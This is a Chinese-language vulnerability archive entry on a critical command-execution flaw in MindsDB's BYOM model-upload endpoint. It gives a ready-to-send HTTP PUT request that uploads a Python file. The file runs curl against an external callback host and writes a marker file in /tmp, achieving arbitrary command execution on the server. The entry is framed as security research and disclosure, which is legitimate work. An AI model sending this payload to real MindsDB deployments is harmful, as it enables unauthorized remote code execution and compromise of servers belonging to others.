---
title: MindsDB /api/handlers/byom/xxxx 命令执行漏洞
cve: ''
severity: 严重
type: 命令执行
vendor: mindsdb
product: MindsDB
published: '2026-02-06'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/paX8XPLsnbd1bFGTgUMiurMfMrt_XxaJpyBmp2NExRbEdCMPrDtI0TLcfw2wewqHOrK6zE9wJLNdLJr7KO_1egiaHY76F9MwnmQ
references:
- https://github.com/nn0nkey/JD-Security-SHENYI-Team/blob/main/MindsDB_BYOM_RCE.md
- https://github.com/advisories/GHSA-9f6m-65v9-x9g2
- https://nvd.nist.gov/vuln/detail/CVE-2026-7711
- https://www.redpacketsecurity.com/cve-alert-cve-2026-7711-n-a-mindsdb/
- https://vuldb.com/vuln/360887
- https://security.snyk.io/package/pip/mindsdb/26.0.1
---

# MindsDB /api/handlers/byom/xxxx 命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/paX8XPLsnbd1bFGTgUMiurMfMrt_XxaJpyBmp2NExRbEdCMPrDtI0TLcfw2wewqHOrK6zE9wJLNdLJr7KO_1egiaHY76F9MwnmQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：命令执行
- **影响产品**：MindsDB
- **收录日期**：2026-02-06
- **PoC 状态**：Public

## 描述

MindsDB 系统的 /api/handlers/byom/{name} 接口存在命令执行漏洞。该接口在处理 BYOM（Bring Your Own Model）模型上传请求时，未对上传的自定义模型代码进行有效的安全校验与隔离，攻击者可通过构造恶意 Python 模型文件，在模型加载或执行过程中触发系统命令执行，从而在服务器上执行任意命令。

## PoC

```http
PUT /api/handlers/byom/11 HTTP/1.1
Host: 
Content-Type: multipart/form-data; boundary=782c58970e7e4529af8949392e92618c
Content-Length: 714
User-Agent: python-requests/2.x.x
Accept-Encoding: gzip, deflate
Accept: */*
Connection: keep-alive

--782c58970e7e4529af8949392e92618c
Content-Disposition: form-data; name="code"; filename="model.py"
Content-Type: text/plain

import os, subprocess
result = subprocess.run(['curl  .requestrepo.com'], capture_output=True, text=True)
open('/tmp/pwned.txt', 'w').write('PWNED: ' + result.stdout)

class MyModel:
    def train(self, df, target, args=None): return self
    def predict(self, df, args=None): return df

--782c58970e7e4529af8949392e92618c
Content-Disposition: form-data; name="modules"; filename="requirements.txt"
Content-Type: text/plain

pandas

--782c58970e7e4529af8949392e92618c
Content-Disposition: form-data; name="type"

inhouse
--782c58970e7e4529af8949392e92618c--
```

独立文件：[`pocs/2026/2026_mindsdb-api-handlers-byom-xxxx-命令执行漏洞.http`](../../pocs/2026/2026_mindsdb-api-handlers-byom-xxxx-命令执行漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://github.com/nn0nkey/JD-Security-SHENYI-Team/blob/main/MindsDB_BYOM_RCE.md
- https://github.com/advisories/GHSA-9f6m-65v9-x9g2
- https://nvd.nist.gov/vuln/detail/CVE-2026-7711
- https://www.redpacketsecurity.com/cve-alert-cve-2026-7711-n-a-mindsdb/
- https://vuldb.com/vuln/360887
- https://security.snyk.io/package/pip/mindsdb/26.0.1
